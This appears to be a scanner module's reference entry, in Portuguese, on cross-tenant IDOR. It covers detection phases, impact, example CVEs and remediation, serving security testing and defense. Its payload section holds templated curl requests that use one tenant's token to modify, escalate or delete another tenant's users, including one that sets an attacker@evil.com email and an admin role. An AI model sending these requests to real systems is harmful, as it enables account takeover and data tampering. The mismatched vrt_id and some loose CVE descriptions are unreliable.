---
id: idor_cross_tenant
title: "Cross-Tenant IDOR (Insecure Direct Object Reference)"
module: "IdorCrossTenant"
severity: "HIGH"
cwe_id: "CWE-639"
cwe_title: "Authorization Bypass Through User-Controlled Key"
cvss_vector: "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N"
vrt_id: "server_security_misconfiguration.lack_of_security_headers"
---

## Summary

Detecta vulnerabilidades de IDOR cross-tenant onde um usuario autenticado pode acessar ou manipular recursos pertencentes a outro tenant/organizacao simplesmente alterando identificadores em requisicoes.

## Description

Cross-Tenant IDOR ocorre em aplicacoes multi-tenant quando o controle de acesso falha em validar que o recurso solicitado pertence ao mesmo tenant do usuario autenticado. Diferente de IDOR simples (acesso entre usuarios do mesmo tenant), cross-tenant IDOR quebra o isolamento entre organizacoes, permitindo acesso a dados de empresas completamente separadas.

O modulo utiliza dois tokens JWT (representando dois tenants diferentes) para testar se requisicoes autenticadas com o token do Tenant A podem acessar recursos do Tenant B. Ele testa endpoints comuns de API (perfil, configuracoes, recursos) substituindo IDs extraidos do JWT e comparando respostas entre os dois contextos de autenticacao.

Fases de deteccao:

1. Cross-tenant PUT/PATCH com dois tokens distintos
2. Manipulacao de ID sequencial em endpoints de escrita (token unico)
3. Cross-tenant DELETE para testar delecao de recursos alheios

## Impact

- Acesso a dados confidenciais de outras organizacoes
- Modificacao de configuracoes de outros tenants
- Exfiltracao em massa de dados entre tenants
- Violacao completa de isolamento multi-tenant
- Potencial comprometimento de compliance (LGPD, GDPR, SOC2)
- Escalacao para takeover de conta em outros tenants

## Payloads and Bypasses

Teste de cross-tenant PUT:

```bash
# Token de Tenant A tentando modificar recurso de Tenant B
curl -X PUT -H 'Content-Type: application/json' \
     -H 'Authorization: Bearer <TOKEN_TENANT_A>' \
     'https://TARGET/api/v1/users/TENANT_B_USER_ID' \
     -d '{"email":"attacker@evil.com","role":"admin"}'
```

Teste de cross-tenant PATCH:

```bash
curl -X PATCH -H 'Content-Type: application/json' \
     -H 'Authorization: Bearer <TOKEN_TENANT_A>' \
     'https://TARGET/api/v1/users/TENANT_B_USER_ID' \
     -d '{"role":"admin"}'
```

Teste de cross-tenant DELETE:

```bash
curl -X DELETE -H 'Authorization: Bearer <TOKEN_TENANT_A>' \
     'https://TARGET/api/v1/users/TENANT_B_USER_ID'
```

Manipulacao de ID sequencial:

```bash
# Descobrir ID do usuario
curl -H 'Authorization: Bearer <TOKEN>' 'https://TARGET/api/me'
# Tentar acessar ID adjacente
curl -X PUT -H 'Content-Type: application/json' \
     -H 'Authorization: Bearer <TOKEN>' \
     'https://TARGET/api/v1/users/<MY_ID+1>' \
     -d '{"name":"CrossTenantTest"}'
```

## Target Context (Crawler Hints)

- **Paths:** `/api/v1/users/`, `/api/v1/organization`, `/api/v1/tenants/`, `/api/v1/accounts/`, `/api/v1/settings`, `/api/v1/resources/`

## Notable CVEs

| CVE | Produto | Ano | Descricao | Tipo |
|-----|---------|-----|-----------|------|
| CVE-2023-35078 | Ivanti EPMM (MobileIron) | 2023 | Authentication bypass e IDOR permitindo acesso a dados de qualquer tenant via API | Auth Bypass + Cross-Tenant IDOR |
| CVE-2024-21893 | Ivanti Connect Secure | 2024 | SSRF + IDOR permitindo acesso cross-tenant a recursos restritos | SSRF + Cross-Tenant Access |
| CVE-2023-34362 | MOVEit Transfer | 2023 | SQLi levando a acesso cross-tenant e exfiltracao massiva de dados | SQLi + Cross-Tenant Data Access |

## Recommendation

Implementar validacao de tenant em todas as camadas de acesso a dados. Usar middleware que injeta tenant_id automaticamente em queries. Nunca confiar em IDs fornecidos pelo cliente para determinar tenant. Implementar testes automatizados de isolamento cross-tenant. Usar row-level security no banco de dados quando disponivel.
